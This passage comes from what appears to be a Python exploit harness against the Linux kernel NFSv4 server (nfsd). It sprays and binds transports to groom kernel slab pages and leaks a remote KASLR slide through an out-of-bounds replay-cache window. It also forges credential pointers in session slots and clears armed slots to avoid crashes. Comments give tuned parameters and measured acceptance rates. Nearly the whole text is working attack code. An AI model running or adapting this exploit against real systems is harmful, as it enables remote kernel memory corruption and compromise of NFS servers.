    for _ in range(int(n)):
        if getattr(ch, "temp_conns", 0) >= cap:
            break
        try:
            c = Z.Transport(ch.p.host, ch.p.port, ch.stats, "s1pre")
            ch.temp_conns += 1
            out.append(c)
        except Exception:                                    # noqa: BLE001
            break
    return out


def _s1_bind_existing(ch, socks, sid):
    """BIND_CONN_TO_SESSION on already-connected transports -> kmalloc-64
    nfsd4_conn, with no new socket allocation."""
    kept = []
    for c in socks:
        try:
            st, body, _f = c.call(
                Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid + Z.p32(1)
                                 + Z.p32(0)]), label="bind_conn")
            ops = Z.walk(body)[1]
        except Exception:                                    # noqa: BLE001
            try:
                c.close()
            except Exception:                                # noqa: BLE001
                pass
            ch.temp_conns -= 1
            continue
        if st == Z.E_OK and ops and not ops[0][1]:
            kept.append(c)
            ch.socks.append(c)
        else:
            c.close()
            ch.temp_conns -= 1
    return len(kept)


def _s1_grow(ch, n):
    """Grow the unbound transport spray (KEEPING the sockets open): the filp
    cache then needs a fresh slab page, and the free page at the buddy head
    right after the victim's slot page is page+1 (measured trace)."""
    fl = _s1_pre_conns(ch, n)
    for c in fl:
        ch.socks.append(c)
    return len(fl)


def s1_quick_vote(ch, sid, offmap, label="r"):
    """Replay ONLY the top pair (0xF00 -> 0xF60) and vote: one RPC, no
    re-arm when the armed state already holds."""
    idx_of = {o: i for i, o in offmap.items()}
    w, t = idx_of.get(0xF00), idx_of.get(0xF60)
    if w is None or t is None:
        return None, {}
    try:
        if ch.armed is None or ch.armed.get("t") != t:
            ch.arm_candidate(sid, w)
        blob, _full = replay_window(ch, sid, t, label="s1q_%s" % label)
    except (Z.Abort, C2.Refuse) as exc:
        rec("slide_window", anchor="0xf60", round=label, accept=False,
            why=str(exc)[:120])
        return None, {}
    sl, info = vote_window(blob, ch)
    rec("slide_window", anchor="0xf60", page1_bytes=0x89, round=label,
        accept=(sl is not None), slide=None if sl is None else hx(sl),
        hits=info.get("best_hits"), second=info.get("second"),
        words=info.get("n_words"), reason=info.get("reason"))
    ch.armed = dict(sid=sid, w=w, t=t, seqid=Z.MARKSEQ,
                    status=Z.E_REPLAY_CACHE)
    return sl, info


def _s1_shake(ch, n):
    """Open+close n transports: recycles order-0 pages around the victim's
    slot page so its page+1 can be re-filled with fresh (stale) content."""
    cs = []
    for _ in range(int(n)):
        try:
            cs.append(Z.Transport(ch.p.host, ch.p.port, ch.stats, "s1shk"))
        except Exception:                                    # noqa: BLE001
            break
    for c in cs:
        try:
            c.close()
        except Exception:                                    # noqa: BLE001
            pass
    return len(cs)


_S1_PREV = {}


S1_KC_EVERY = int(os.environ.get("TF_KC_VICTIM_EVERY", "1"))


def s1_kc_victim(ch, sid, k):
    """S1 instrument: the victim's slot page, its page+1 class, and whether
    either rotated since the previous victim.  Never feeds a decision.
    TF_KC_VICTIM_EVERY=n instruments every n-th victim (a session scan costs
    ~40 s of kcore reads)."""
    if not KCX.on or (S1_KC_EVERY > 1 and k % S1_KC_EVERY):
        return None
    sl = KCX.sess(sid)
    if not sl:
        rec("kc_slide_victim", k=k, why="session not found")
        return None
    slots = [KCX.q(sl + 176 + 8 * q) for q in range(SLOTS)]
    page = slots[0] & ~0xFFF
    pg = KCX.page(page) or {}
    p1 = page + 0x1000
    try:
        mem = KCX.read(p1, 0x1000)
    except ValueError:
        rec("kc_slide_victim", k=k, slot_page=hx(page), why="page+1 unmapped")
        return None
    lo, hi = 0xFFFFFFFF80000000, 0xFFFFFFFFC0000000
    words = [struct.unpack_from("<Q", mem, i)[0] for i in range(0, 0xFF8, 8)]
    n_txt = sum(1 for w in words if lo <= w < hi)
    nconn = 0
    for o in range(0, 0x1000 - CN + 1, CN):
        if C2.is_conn(mem, o):
            nconn += 1
    im = KCX.page(p1) or {}
    sig = sum(1 for b in mem if b)
    prev = _S1_PREV.get("page")
    d = dict(k=k, slot_page=hx(page), page1=hx(p1),
             slot_inuse=pg.get("inuse"), slot_objects=pg.get("objects"),
             p1_inuse=im.get("inuse"), p1_objects=im.get("objects"),
             text_words=n_txt, conns=nconn, nonzero=sig,
             p1_q0=[hx(q) for q in words[:6]],
             same_slot_page=(page == prev),
             same_p1=(sig == _S1_PREV.get("sig")))
    # raw text words help name the page without a decision
    d["txt"] = [hx(w) for w in words if lo <= w < hi][:6]
    rec("kc_slide_victim", **d)
    _S1_PREV.update(page=page, sig=sig)
    return d


S1_TRACE = os.environ.get("TF_KC_TRACE", "0") in ("1", "yes", "true")


def s1_p1(ch, page, label, extra=None):
    """One page+1 census row (instrument only)."""
    p1 = page + 0x1000
    try:
        mem = KCX.read(p1, 0x1000)
    except ValueError:
        rec("kc_trace", step=label, slot_page=hx(page), why="unmapped")
        return
    lo, hi = 0xFFFFFFFF80000000, 0xFFFFFFFFC0000000
    words = [struct.unpack_from("<Q", mem, i)[0] for i in range(0, 0xFF8, 8)]
    n_txt = sum(1 for w in words if lo <= w < hi)
    im = KCX.page(p1) or {}
    hdr = KCX.read(VMEMMAP + ((p1 - PAGE_OFF) >> 12) * 64, 64)
    flags = struct.unpack_from("<Q", hdr, 0)[0]
    mapping = struct.unpack_from("<Q", hdr, 0x18)[0]
    rc = struct.unpack_from("<I", hdr, 0x34)[0]
    d = dict(step=label, slot_page=hx(page), page1=hx(p1),
             p1_inuse=im.get("inuse"), p1_objects=im.get("objects"),
             flags=hx(flags), mapping=hx(mapping), refcount=rc,
             nonzero=sum(1 for b in mem if b), text_words=n_txt,
             txt=[hx(w) for w in words if lo <= w < hi][:6],
             p1_head=mem[:32].hex())
    if extra:
        d.update(extra)
    rec("kc_trace", **d)


def s1_trace_steps(ch, sid):
    """Which allocation (if any) puts a page in the victim's page+1?"""
    sl = KCX.sess(sid)
    if not sl:
        rec("kc_trace", step="sess", why="not found")
        return
    page = KCX.q(sl + 176) & ~0xFFF
    s1_p1(ch, page, "created")
    opened = []
    for target in (1, 2, 4, 8, 16, 32, 48):
        while len(opened) < target:
            try:
                opened.append(Z.Transport(ch.p.host, ch.p.port, ch.stats,
                                          "s1trc"))
            except Exception:                                # noqa: BLE001
                break
        s1_p1(ch, page, "open%d" % len(opened))
    bound = 0
    for i, c in enumerate(opened):
        try:
            st, body, _f = c.call(
                Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid + Z.p32(1)
                                 + Z.p32(0)]), label="bind_conn")
            ops = Z.walk(body)[1]
            if st == Z.E_OK and ops and not ops[0][1]:
                bound += 1
        except Exception:                                    # noqa: BLE001
            break
        if bound in (1, 8, 42, 48):
            s1_p1(ch, page, "bind%d" % bound)
    s1_p1(ch, page, "bound%d" % bound)
    ok = ch.prime_null(sid, SLOTS)
    s1_p1(ch, page, "prime_null%d" % ok)
    for d in range(2):
        try:
            ch.cn.create_session(ch.p.maxresp_cached, SLOTS, "s1dm%02d" % d)
        except Exception:                                    # noqa: BLE001
            break
    s1_p1(ch, page, "dummy2")
    more = []
    for _ in range(48):
        try:
            more.append(Z.Transport(ch.p.host, ch.p.port, ch.stats, "s1tr2"))
        except Exception:                                    # noqa: BLE001
            break
    s1_p1(ch, page, "open_more%d" % len(more))
    for c in more:
        try:
            c.close()
        except Exception:                                    # noqa: BLE001
            pass
    s1_p1(ch, page, "closed_more")
    for c in opened:
        try:
            c.close()
        except Exception:                                    # noqa: BLE001
            pass
    s1_p1(ch, page, "closed_all")


def s1_one_victim(ch, k, cfg):
    """One slide victim with the S1 groom knobs.  Returns (slide|None, info)."""
    base_socks = len(ch.socks)
    fill0 = _s1_pre_conns(ch, cfg["filler_before"]) if cfg["filler_before"] \
        else []
    pre = _s1_pre_conns(ch, cfg["pre"]) if cfg["pre"] else []
    try:
        sid, cached, reqs = ch.new_slot_session(ch.p.maxresp_cached, SLOTS,
                                                "slide%02d" % k)
        if S1_TRACE and k == 0:
            s1_trace_steps(ch, sid)
        made = 0
        if pre:
            made += _s1_bind_existing(ch, pre, sid)
        if cfg["nconn"]:
            made += ch.bind_conns(sid, cfg["nconn"])
        # unbound transports: each is a struct file + sock + skb; enough of
        # them drain the filp partial list so a FRESH filp slab page is taken
        # from the buddy -- and the buddy head right after the victim's slot
        # page allocation is that page's sibling (page+1).  Measured: the
        # 33rd..48th open is where page+1 turns 0x00.. -> 12 text words.
        filln = 0
        for _c in fill0:
            ch.socks.append(_c)
            filln += 1
        if cfg["filler"]:
            fl = _s1_pre_conns(ch, cfg["filler"])
            for _c in fl:
                ch.socks.append(_c)
            filln += len(fl)
            rec("s1_filler", k=k, made=len(fl), total=filln)
        ch.prime_null(sid, SLOTS)
        succ = {i: None for i in range(SLOTS)}
        ch.succm[sid] = succ
        ch.pairs[sid] = []
        found = ch.discover(sid, SLOTS, succ)
        off, _blob, info = wire_map(ch, sid, SLOTS)
        if off is None:
            rec("slide_victim", k=k, sid=sid.hex(), conns=made, pairs=found,
                why="no wire map: %s" % info)
            return None, {}
        ch.map_offsets(sid, off)
        kcd = s1_kc_victim(ch, sid, k)
        sl, sv = vote_windows(ch, sid, off)
        r = 0
        # HAZARD (measured 2026-11-29): re-arming the SAME anchor after the
        # first window is fatal.  arm_candidate stores on w=0xF00, but that
        # slot already carries the 42-byte arm tag in cr_group_info
        # (GROUP_INFO=0xfffffe0000000008) from the 0xF60 arm, so the store's
        # free_svc_cred() -> put_group_info(GROUP_INFO) pfaults in
        # cpu_entry_area and kills the nfsd thread (CR2=0xfffffe0000000008).
        # One full-page (0xF60) sample per victim is all we get: re-sampling
        # means a NEW victim session (the k loop), not a re-arm.
        while sl is None and cfg["quick"] and r < cfg["rounds"] - 1:
            r += 1
            if cfg["grow"]:
                sh = _s1_grow(ch, cfg["grow"])
            else:
                sh = _s1_shake(ch, cfg["shake"])
            sl, sv2 = s1_quick_vote(ch, sid, off, "r%d" % r)
            rec("slide_round", k=k, round=r, grew=sh,
                accept=(sl is not None),
                words=sv2.get("n_words"), hits=sv2.get("best_hits"),
                reason=sv2.get("reason"))
            if sl is not None:
                sv = sv2
        rec("slide_victim", k=k, sid=sid.hex(), conns=made, pairs=found,
            mapped=len(off), rounds=r + 1, kc_p1=(None if not kcd else dict(
                text_words=kcd["text_words"], conns=kcd["conns"],
                p1_inuse=kcd["p1_inuse"], same_p1=kcd["same_p1"])),
            slide=None if sl is None else hx(sl), info=sv)
        if sl is not None:
            log("[S] remote slide %#x from victim %d (%d conns, %d round(s))"
                % (sl, k, made, r + 1))
        return sl, sv
    except (Z.Abort, C2.Refuse, C2.ListBug, OSError) as exc:
        rec("slide_victim", k=k, why=str(exc)[:200])
        return None, {}
    finally:
        if not cfg["keep"]:
            try:
                ch.drop_groom(base_socks)
            except Exception:                                # noqa: BLE001
                pass


def _s1_cfg():
    return dict(
        warm=int(os.environ.get("TF_WARM", "48")),
        warm_prime=os.environ.get("TF_WARM_PRIME", "0") in ("1", "yes", "true"),
        nconn=int(os.environ.get("TF_NCONN", "48")),
        pre=int(os.environ.get("TF_PRE", "48")),
        keep=os.environ.get("TF_KEEP", "0") in ("1", "yes", "true"),
        dummy=int(os.environ.get("TF_DUMMY", "0")),
        filler=int(os.environ.get("TF_FILLER", "96")),
        filler_before=int(os.environ.get("TF_FILLER_BEFORE", "0")),
        warmup=int(os.environ.get("TF_WARMUP", "1")),
        rounds=int(os.environ.get("TF_ROUNDS", "1")),
        shake=int(os.environ.get("TF_SHAKE", "0")),
        grow=int(os.environ.get("TF_GROW", "0")),
        quick=os.environ.get("TF_QUICK", "0") in ("1", "yes", "true"),
        all=os.environ.get("TF_SLIDE_ALL", "0") in ("1", "yes", "true"))


def remote_slide(ch, maxv):
    """TF-A's remote KASLR slide, ported to this harness (S1 knobs added).

    The end-game victim is primed with 14-gid AUTH_UNIX creds (the triplet),
    and its page+1 carries no text pointers (measured i31/i32: 0 words).  TF-A
    measured the lever separately: FILL + WARM unprimed 42-slot sessions, then
    a 42-slot session with a conn spray RIGHT AFTER CREATE_SESSION, prime_null
    (AUTH_NULL -> no group_info), then the OOB window votes r3x3.  The slide is
    global, so it is acquired here on dedicated victims and the end-game chain
    reuses it.  Nothing in this function touches kcore.

    Defaults are the measured winning groom (2026-11-29 task force, 54% ->
    84% per-victim acceptance): TF_PRE=48 transports connected BEFORE
    CREATE_SESSION (bound after), TF_FILLER=96 unbound transports kept open
    after the binds, TF_WARMUP=1 throwaway cycle.  TF_PRE=0 TF_FILLER=0
    TF_WARMUP=0 restores the historical behaviour.  Other knobs:
    TF_WARM_PRIME=1 primes the warm sessions (drains kmalloc-64), TF_KEEP=1
    keeps a failed victim's sockets alive, TF_DUMMY=n 42-slot sessions kept
    between victims, TF_ROUNDS/TF_SHAKE = shake-and-re-replay rounds inside
    one victim."""
    cfg = _s1_cfg()
    t0 = time.time()
    for k in range(cfg["warm"]):
        try:
            wsid, _c, _r = ch.cn.create_session(ch.p.maxresp_cached, SLOTS,
                                               "warm%02d" % k)
            if cfg["warm_prime"]:
                ident = ch.new_ident("sw%03d" % k)
                ch.idents.append(ident)
                ch.prime_victim(wsid, SLOTS, ident)
        except Exception:                                    # noqa: BLE001
            break
    rec("slide_warm", sessions=cfg["warm"], prime=cfg["warm_prime"],
        seconds=round(time.time() - t0, 2))
    # measured: victims 0-1 accept 2/10 while k>=2 accepts ~7/10, i.e. the
    # first groom cycle lands on a cold filp cache.  One throwaway cycle makes
    # the first counted victim behave like the steady state.
    for u in range(cfg["warmup"]):
        slu, _svu = s1_one_victim(ch, -1 - u, cfg)
        rec("slide_warmup", u=u, accept=(slu is not None))
        if slu is not None and not cfg["all"]:
            return slu, _svu
    for k in range(maxv):
        if k and cfg["dummy"]:
            for d in range(cfg["dummy"]):
                try:
                    ch.cn.create_session(ch.p.maxresp_cached, SLOTS,
                                         "dummy%02d" % d)
                except Exception:                            # noqa: BLE001
                    break
        sl, sv = s1_one_victim(ch, k, cfg)
        if sl is not None and not cfg["all"]:
            return sl, sv
    return None, {}

def build_victim(ch, args, index=0):
    if index == 0 and not getattr(ch, "_tf2_filled", False):
        ch.fill96(why="before the TF-2b victim")
    found = ch.p1_victim(index)
    sid = ch.vsid
    rec("victim", sid=sid.hex(), ident=ch.ident.tag, pairs=found,
        marks=ch.marks, probes=ch.probes, gid_base=ch.ident.gid_base,
        uid_base=Z.UID_BASE, primed=SLOTS)
    if KCX.on and KC_SESS:
        sl = KCX.sess(sid)
        if sl:
            kaddrs = [KCX.q(sl + 176 + 8 * k) for k in range(SLOTS)]
            rec("kc_slots", page=hx(kaddrs[0] & ~0xFFF),
                single_page=len({a & ~0xFFF for a in kaddrs}) == 1)
        else:
            rec("kc_slots", why="session not found in kcore")
    return sid


def anchor_pair(ch, sid, offmap, ot):
    """(w, t) indices for the anchor at page offset ot."""
    idx_of = {o: i for i, o in offmap.items()}
    t = idx_of.get(ot)
    w = idx_of.get(ot - Z.SLOT_STRIDE)
    if t is None or w is None:
        return None, None
    if ch.succ_of(sid).get(w) != t:
        if ch.discover_pair(sid, w, SLOTS) is None:
            return w, None
    return w, t


def gradient_blob(ch, sid, offmap, ot):
    w, t = anchor_pair(ch, sid, offmap, ot)
    if t is None:
        raise Z.Abort("anchor pair at %#x not proven" % ot)
    if ch.armed is None or ch.armed.get("t") != t:
        ch.arm_candidate(sid, w)
    blob, full = replay_window(ch, sid, t, label="blob%#x" % ot)
    off, nrec = geometry_off(blob)
    rec("blob", anchor=hx(ot), w=w, t=t, records=nrec, geo_off=hx(off),
        reply=len(full), blob_len=len(blob))
    if off is not None and off != ot:
        raise Z.Abort("blob at %#x says its successor sits at %#x: the wire "
                      "map is wrong" % (ot, off))
    ch.armed = dict(sid=sid, w=w, t=t, seqid=Z.MARKSEQ, status=Z.E_REPLAY_CACHE)
    return blob, w, t


def triplets_from_blob(blob, offmap, ot):
    recs = {}
    for oj in sorted(offmap.values()):
        if oj <= ot:
            continue
        r = parse_rec(blob, ot, oj)
        if r and r["gi"] and (r["gi"] >> 48) == 0xFFFF and not (r["gi"] & 0x3F):
            recs[oj] = (r["gi"], offmap_idx(offmap, oj))
    out = []
    gis = {g: (o, i) for o, (g, i) in recs.items()}
    for P, (o1, i1) in sorted(gis.items()):
        if P & 0x3F or (P & 0xFFF) + 0x80 + CN > 0x1000:
            continue
        if P + 0x40 in gis and P + 0x80 in gis:
            out.append(dict(P=P, offs=[o1, gis[P + 0x40][0], gis[P + 0x80][0]],
                            idx=[i1, gis[P + 0x40][1], gis[P + 0x80][1]]))
    return out, recs


def offmap_idx(offmap, oj):
    for i, o in offmap.items():
        if o == oj:
            return i
    return None


def pick_anchor(ch, sid, offmap, min_above=3):
    """Lowest page offset with a mark-proven writer and enough successors."""
    idx_of = {o: i for i, o in offmap.items()}
    offs = sorted(offmap.values())
    for ot in offs:
        w_off = ot - Z.SLOT_STRIDE
        if ot <= 0 or w_off not in idx_of or ot not in idx_of:
            continue
        if not Z.copy_fits(w_off, Z.ARM_COPY):
            continue
        if len([o for o in offs if o > ot]) < min_above:
            continue
        w, t = idx_of[w_off], idx_of[ot]
        if ch.succ_of(sid).get(w) != t:
            if ch.discover_pair(sid, w, SLOTS) is None:
                continue
        return ot, w, t
    return None, None, None


def free_pair(ch, sid, offmap, exclude):
    """A mark-proven pair (w,t) of this victim whose slots we may clobber."""
    idx_of = {o: i for i, o in offmap.items()}
    for o in sorted(offmap.values()):
        if o <= 0 or (o - Z.SLOT_STRIDE) not in idx_of:
            continue
        w, t = idx_of[o - Z.SLOT_STRIDE], idx_of[o]
        if w in exclude or t in exclude:
            continue
        if ch.succ_of(sid).get(w) != t:
            continue
        if not Z.copy_fits(o - Z.SLOT_STRIDE, Z.ARM_COPY):
            continue
        return w, t
    raise Z.Abort("no free (w,t) pair outside %s" % sorted(exclude))


def free_pairs(ch, sid, offmap, exclude, k):
    """k distinct mark-proven pairs whose two slots we may clobber."""
    idx_of = {o: i for i, o in offmap.items()}
    out = []
    ex = set(exclude)
    for o in sorted(offmap.values()):
        if len(out) >= k:
            break
        if o <= 0 or (o - Z.SLOT_STRIDE) not in idx_of:
            continue
        w, t = idx_of[o - Z.SLOT_STRIDE], idx_of[o]
        if w in ex or t in ex:
            continue
        if ch.succ_of(sid).get(w) != t:
            continue
        if not Z.copy_fits(o - Z.SLOT_STRIDE, Z.ARM_COPY):
            continue
        out.append((w, t))
        ex.update((w, t))
    Z.need(len(out) == k, "only %d/%d usable (w,t) pair(s)", len(out), k)
    return out


def vote_windows(ch, sid, offmap):
    """Pass-1 slide vote on the page+1 part of the leak.  Independent of GI
    co-location: a page+1 that carries filp/kobject text pointers votes."""
    wins = []
    idx_of = {o: i for i, o in offmap.items()}
    # the armed slot t exposes [t+0x47, +4096): t = 0xF60 gives the whole
    # page+1 (4007 B), every other anchor the same page, less of it.
    for ot in (0xF60, 0xF00, Z.ARM_OFF_ALT, 0xDE0):
        if ot not in idx_of or (ot - Z.SLOT_STRIDE) not in idx_of:
            continue
        if not Z.copy_fits(ot - Z.SLOT_STRIDE, Z.ARM_COPY):
            continue
        try:
            w, t = anchor_pair(ch, sid, offmap, ot)
            if t is None:
                continue
            ch.arm_candidate(sid, w)
            blob, full = replay_window(ch, sid, t, label="slide%#x" % ot)
        except (Z.Abort, C2.Refuse) as exc:
            log("[S] window %#x unavailable: %s" % (ot, exc))
            continue
        ch.armed = dict(sid=sid, w=w, t=t, seqid=Z.MARKSEQ,
                        status=Z.E_REPLAY_CACHE)
        page1 = 0x1000 - (ot + OOB)
        if KCX.on:
            sl0 = KCX.sess(sid)
            if sl0:
                base = KCX.q(sl0 + 176) & ~0xFFF
                p1 = KCX.read(base + 0x1000, 0x1000)
                lo, hi = 0xffffffff80000000, 0xffffffffc0000000
                n_txt = sum(1 for i in range(0, 0xFF8, 8)
                            if lo <= struct.unpack_from("<Q", p1, i)[0] < hi)
                off = len(blob) - 0x1000 + 0x1000  # 4096-byte blob
                seg = blob[0x1000 - (0x59 if ot == 0xF60 else 0):]
                kc1 = p1
                n_eq = sum(1 for a, b in zip(seg[:len(kc1)], kc1) if a == b)
                rec("kc_slide_window", anchor=hx(ot), page1_text_words=n_txt,
                    blob_page1_eq=n_eq, blob_page1_len=len(seg),
                    page1_head=p1[:48].hex())
        sl, info = vote_window(blob, ch)
        rec("slide_window", anchor=hx(ot), page1_bytes=page1,
            accept=(sl is not None), slide=None if sl is None else hx(sl),
            hits=info.get("best_hits"), second=info.get("second"),
            words=info.get("n_words"), reason=info.get("reason"),
            truth=hx(_slide_truth()))
        wins.append((ot, sl))
        acc = [x for _o, x in wins if x is not None]
        if acc:
            if len(acc) >= 2 and acc[0] != acc[1]:
                rec("slide_conflict", votes=[hx(x) for x in acc])
                return None, dict(conflict=True)
            return acc[0], dict(windows=[hx(o) for o, _s in wins],
                                accepts=len(acc))
    return None, dict(windows=[hx(o) for o, _s in wins], accepts=0)


# ------------------------------------------------------------------- vehicle
def prime_clean(ch, sid, n):
    """Prime every vehicle slot with AUTH_UNIX(uid 0, gid 0, ZERO gids).

    NOT AUTH_NULL: measured (`vehicle_verify` census, i4/i5), an AUTH_NULL
    request's `rq_cred.cr_group_info` is a LEFTOVER pointer from the previous
    request served by that nfsd thread, and `copy_cred()` (nfs4state.c:2330)
    stores it in the slot + get_group_info() bumps it.  So ~half of the
    AUTH_NULL-primed slots ended up owning ONE OF THE VICTIM'S LIVE
    group_infos -- a put_group_info() at DESTROY would have freed P+/-0x40.
    With AUTH_UNIX and zero gids, `svcauth_unix_accept` -> `groups_alloc(0)`
    gives every slot ITS OWN kmalloc-8 group_info (usage 1, ngroups 0), which
    DESTROY frees cleanly; nothing kmalloc-64 is allocated by the request."""
    cred = Z.cred_unix(0, 0, (), host=b"tf2b")
    ok = 0
    for i in range(n):
        if ch.cn.sequence(sid, 1, 0, i, cred=cred, label="prime")[0] == Z.E_OK:
            ok += 1
            ch.seqid[(sid, i)] = 2
    return ok


def build_vehicle(ch, tag="veh"):
    n = SLOTS
    sid, cached, reqs = ch.new_slot_session(Z.MAXRESP_CACHED, n, "create_" + tag)
    Z.need(cached == Z.MAXRESP_CACHED and reqs >= n,
           "%s: granted cached=%d maxreqs=%d", tag, cached, reqs)
    ok = prime_clean(ch, sid, n)
    Z.need(ok >= n - 2, "%s: only %d/%d slots primed", tag, ok, n)
    succ = {i: None for i in range(n)}
    ch.succm[sid] = succ
    ch.pairs[sid] = []
    ch.discover(sid, n, succ)
    off, blob, info = wire_map(ch, sid, n)
    Z.need(off is not None, "%s: no wire map (%s)", tag, info)
    ch.map_offsets(sid, off)
    rec("vehicle", tag=tag, sid=sid.hex(), pairs=sum(
        1 for t in succ.values() if t is not None), map=len(off))
    return dict(tag=tag, sid=sid, n=n, succ=succ, off=off, forged={})


def vehicle_plan(veh):
    """anchor = the lowest mapped successor; 3 victims above anchor+0x60,
    principals assigned in ascending slot index (== the DESTROY kfree order)."""
    sid, succ, off = veh["sid"], veh["succ"], veh["off"]
    pairs = [(s, t) for s, t in sorted(succ.items())
             if t is not None and off.get(t) is not None and off.get(s) is not None]
    Z.need(len(pairs) >= 4, "%s: only %d mapped pair(s)", veh["tag"], len(pairs))
    pairs.sort(key=lambda p: off[p[1]])
    anchor_src, anchor = pairs[0]
    d_off = off[anchor] - Z.SLOT_STRIDE
    Z.need(off[anchor_src] == d_off, "%s: anchor writer offset mismatch", veh["tag"])
    pool = [(s, t) for (s, t) in pairs
            if t not in (anchor, anchor_src) and s not in (anchor_src, anchor)
            and off[t] >= d_off + Z.VICTIM_MIN_MARGIN]
    Z.need(len(pool) >= 3, "%s: only %d usable victim(s)", veh["tag"], len(pool))
    pool.sort(key=lambda p: p[1])                      # ascending SLOT INDEX
    chosen = pool[:3]
    Z.need(len({p[1] for p in chosen}) == 3 and len({p[0] for p in chosen}) == 3,
           "%s: pairs are not disjoint", veh["tag"])
    for s, t in chosen:
        Z.need(s not in {p[1] for p in chosen}, "%s: a forge writer is a victim",
               veh["tag"])
    Z.need(d_off <= Z.ARM_D_MAX_FOR3, "%s: d=%#x above the 3-forge limit",
           veh["tag"], d_off)
    return dict(anchor=anchor, anchor_src=anchor_src, d_off=d_off,
                plan=[dict(src=s, dst=t, off=off[t]) for s, t in chosen])


def vehicle_forge(ch, veh, vp, principals):
    sid = veh["sid"]
    plan = vp["plan"]
    Z.need(len(principals) == len(plan), "principal count")
    anchor, asrc = vp["anchor"], vp["anchor_src"]
    for p in plan:
        # never forge the reserved anchor pair (see vehicle_plan_n)
        Z.need(p["dst"] not in (anchor, asrc) and p["src"] not in (anchor, asrc),
               "%s: forge slot %s uses the reserved anchor pair (%s,%s)",
               veh["tag"], p["dst"], anchor, asrc)
    for p, addr in zip(plan, principals):
        st = ch.store(sid, p["src"], C2.build_forge(addr), "forge",
                      succ_idx=p["dst"])
        Z.need(st == Z.E_OK, "%s: forge store -> %s", veh["tag"],
               Z.status_name(st))
        p["addr"] = addr
        veh["forged"][p["dst"]] = addr
        ch.armed_log = [x for x in ch.armed_log
                        if not (x["sid"] == sid and x["w"] == p["src"])]
        log("[V] forge slot %d (off %#x) via writer %d: cr_principal=%#x"
            % (p["dst"], p["off"], p["src"], addr))
    return plan


def vehicle_repair(ch, veh, bad_offs):
    """Clear a marked-but-not-disarmed successor: the ONLY safe write is the
    disarm tag sent through the successor's mark-proven writer (a store ON the
    marked slot would run put_group_info(GROUP_INFO))."""
    sid = veh["sid"]
    by_off = {o: i for i, o in veh["off"].items()}
    fixed = []
    for off in bad_offs:
        t = by_off.get(off)
        w = next((a for a, b in veh["succ"].items() if b == t), None)
        if t is None or w is None:
            fixed.append(dict(off=hx(off), why="no writer"))
            continue
        try:
            st, q, tried = store_sweep(ch, sid, w, Z.build_disarm(), "repair", 1)
        except (Z.Abort, C2.Refuse) as exc:
            fixed.append(dict(off=hx(off), w=w, why=str(exc)[:80]))
            continue
        if st in Z.STORE_OK:
            v = Z.seqid_after_store(len(Z.build_disarm()))
            ch.seqid[(sid, t)] = ((v or 0) + 1) & 0xFFFFFFFF
        fixed.append(dict(off=hx(off), w=w, status=st, ok=st in Z.STORE_OK))
    rec("vehicle_repair", tag=veh["tag"], fixed=fixed)
    return fixed


def disarm_vehicle_strict(ch, veh):
    """Clear every armed slot of the vehicle with a store_sweep that REQUIRES
    E_OK.  A toleranted 10076 (STORE_TOLERANT! zf_exploit3.py:212) means the
    disarm did NOT land and the successor keeps the arm tag's
    cr_group_info = GROUP_INFO (0xfffffe0000000008): put_group_info() on that
    at DESTROY is a write into cpu_entry_area -> oops.  Measured: exactly one
    such slot per vehicle (the armed anchor) before this step."""
    sid, left, done = veh["sid"], 0, 0
    forged_dst = set(veh["forged"])
    todo = [a for a in list(ch.armed_log)
            if a["sid"] == sid and a.get("t") not in forged_dst]
    for a in todo:
        w, t = a["w"], a.get("t")
        if w in forged_dst:
            rec("disarm2_fail", w=w, t=t, why="armed writer is itself forged")
            left += 1
            continue
        try:
            st, q, tried = store_sweep(ch, sid, w, Z.build_disarm(), "disarm2", 1)
        except (Z.Abort, C2.Refuse) as exc:
            rec("disarm2_fail", w=w, t=t, why=str(exc)[:120])
            left += 1
            continue
        if st in Z.STORE_OK:
            done += 1
            v = Z.seqid_after_store(len(Z.build_disarm()))
            ch.seqid[(sid, t)] = ((v or 0) + 1) & 0xFFFFFFFF
            ch.armed_log = [x for x in ch.armed_log
                            if not (x["sid"] == sid and x["w"] == w)]
        else:
            rec("disarm2_fail", w=w, t=t, status=st, n=len(tried))
            left += 1
    rec("vehicle_disarm2", tag=veh["tag"], armed=len(todo), cleared=done,
        left=left)
    Z.need(left == 0, "%s: %d armed slot(s) could not be disarmed", veh["tag"],
           left)
    return done


def kc_vehicle_audit(ch, veh, P=None):
    """Instrument only: read the vehicle's 42 slots out of kcore and prove
    every cred is free-path safe (gi == 0, or our own groups_alloc(0) with
    usage >= 1).  Nothing here feeds a decision."""
    if not KCX.on:
        return None
    sl = KCX.sess(veh["sid"])
    if not sl:
        rec("kc_vehicle", tag=veh["tag"], why="session not found")
        return None
    addrs = [KCX.q(sl + 176 + 8 * k) for k in range(veh["n"])]
    bad, gi = [], []
    for a in addrs:
        r = Z.parse_slot_bytes(KCX.read(a, C2.SLOT_SIZE))
        if not r:
            bad.append("unreadable")
            continue
        if r["gi"]:
            try:
                raw = KCX.read(r["gi"], 8)
                ng = struct.unpack_from("<I", raw, 4)[0]
                us = struct.unpack_from("<I", raw, 0)[0]
            except ValueError:
                ng, us = -1, 0
            gi.append(dict(addr=hx(r["gi"]), ngroups=ng, usage=us))
            if ng != 0 or us < 1:
                bad.append("%#x: gi=%#x ngroups=%d usage=%d"
                           % (a, r["gi"], ng, us))
        if P is not None and r["gi"] in (P, P + 0x40, P + 0x80):
            bad.append("%#x: gi points at the triplet" % a)
    base = addrs[0] & ~0xFFF if addrs else None
    out = dict(tag=veh["tag"], slots=len(addrs),
               pages=len({a & ~0xFFF for a in addrs}), page=hx(base),
               inuse=None if base is None else (KCX.page(base) or {}).get("inuse"),
               objects=None if base is None else (KCX.page(base) or {}).get("objects"),
               offsets_ok=(sorted(a - base for a in addrs) ==
                           [0x60 * i for i in range(veh["n"])]) if addrs else None,
               gi_n=len(gi), gi_head=gi[:6], bad=bad[:8], n_bad=len(bad))
    rec("kc_vehicle", **out)
    Z.need(not bad, "%s: kcore audit: %s", veh["tag"], bad[:4])
    return out


def vehicle_verify(ch, veh, vp, fatal=True):
    """Wire-only: arm the anchor, replay it and decode the three forged
    records out of the window (7 fields each), then check every own-page
    record's cred is free-path safe (gi == 0 or our own groups_alloc(0)).

    The ARMED anchor's successor legitimately carries cr_group_info =
    GROUP_INFO (that is the arm tag); it is excluded here and must be cleared
    by disarm_vehicle_strict() before the DESTROY.  Returns the bad list."""
    sid = veh["sid"]
    anchor, asrc = vp["anchor"], vp["anchor_src"]
